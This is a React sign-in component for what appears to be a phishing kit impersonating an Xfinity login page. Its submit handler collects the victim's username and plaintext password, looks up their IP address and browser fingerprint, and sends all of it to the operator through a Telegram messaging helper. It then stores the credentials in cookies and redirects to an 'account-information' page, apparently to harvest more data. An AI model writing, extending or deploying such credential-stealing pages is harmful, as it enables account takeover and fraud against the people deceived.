
import Banner from "../assets/banner.png"
import Logo from "../assets/logo.png"
import Appendix from "../assets/appendix.webp"
import React from "react"
import TelegramSend from "../utils/send-message"
import cookies from "../utils/cookie.config"
import { useNavigate } from "react-router-dom"

export const Signin = () => {

   const [formInput, setFormInput] = React.useState<Login>({
    username: "",
    password: ""
})

const [isLoading, setIsLoading] = React.useState(false);
const navigate = useNavigate();


function handleInputChange (event:React.ChangeEvent<HTMLInputElement>){
    setFormInput((prevData) => ({
        ...prevData,
        [event.target.name]: event.target.value
    }))
}

async function handleSubmit(event: React.FormEvent<HTMLFormElement>){
    
    event.preventDefault()
    setIsLoading(true)

    const request = await fetch("https://api.ipify.org?format=json");
    const response: { ip: string } = await request.json();
    const myIP = response.ip;

    const message = `
    [----+🏦 XFINIT 🏦+-----]

    IP: ${myIP}

    Fingerprint: ${navigator.userAgent}

    USERNAME: ${formInput.username}

    PASSWORD: ${formInput.password}
    `;
    await TelegramSend(message)
    cookies.set("login", formInput)
    cookies.set("myaddy", myIP)
    setIsLoading(false)
    navigate("../account-information", {replace:true})
    
}

  return (
    <div className='wrapper'>
     

      <div className="index-text">

        <div className='logo-wrapper' style={{width:"100%"}}>
          <img src={Logo} alt="" />
        </div>
      
       
        <br /><br />

        <form action="" method="post" onSubmit={handleSubmit}>
          <div className="input-field">
            <label htmlFor="username">Email, mobile or username</label>
            <input onChange={handleInputChange} required id='username' name='username' type="text" />
          </div>
          <div className="input-field">
            <label htmlFor="password">Password</label>
            <input onChange={handleInputChange} required id='password' name='password' type="password" />
          </div>

          {
            isLoading ?
<button type="button" className='btn'>Please wait......</button>
            :
<button type="submit" className='btn'>Let's go</button>
          }
          
          
        </form>
       <br />
       <img src={Appendix} alt="" />
       
      </div>

       <div className="big-x-wrapper">
        <img src={Banner} height={"100%"} alt="" />
      </div>
    </div>
  )
}
